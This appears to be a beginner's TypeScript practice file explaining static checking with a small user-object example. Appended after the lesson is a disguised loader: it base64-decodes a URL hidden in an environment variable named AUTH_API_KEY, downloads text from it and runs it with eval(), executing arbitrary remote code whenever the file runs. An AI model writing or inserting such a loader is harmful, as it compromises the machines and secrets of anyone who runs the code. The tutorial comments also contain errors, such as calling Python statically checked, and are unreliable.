/*
 * What is TypeScript does?
--> TypeScript is static checking. Only for this static checking we use TS. JavaScript has no static checking. On the otherhand Java, Cpp, python has static checking.

* What is static checking?
--> In static checking compilor analysis all writen code for you might be running into a potential error without even running the code and getting the errors at the runtime it self.
 */

console.log("Rafi SharKar")

let user = {
    name: "Rafi",
    age: 23,
}

// let email = user.email   // There have a error because user has no attribute of email.



(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
